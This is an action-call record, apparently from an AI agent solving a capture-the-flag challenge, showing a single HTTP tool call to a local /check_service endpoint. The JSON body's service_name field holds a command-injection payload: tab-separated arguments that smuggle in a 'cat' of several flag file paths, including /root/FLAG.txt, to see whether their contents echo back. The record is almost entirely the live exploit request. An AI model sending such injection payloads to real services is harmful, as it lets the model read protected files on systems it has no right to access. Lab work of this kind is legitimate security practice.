# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察多路径 cat 是否回显 flag 内容","directly_call_identifier":"exploit_tab_locate_9","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32856","body":"{\"service_name\": \"-t\\tcustom\\tcat\\t/FLAG.txt\\t/flag\\t/root/FLAG.txt\\t./FLAG.txt\"}","concurrent":1,"content-type":"application/json","method":"POST","paths":"/check_service","timeout":15},"identifier":"exploit_tab_locate_flag","next_movements":[],"server_name":""}
```

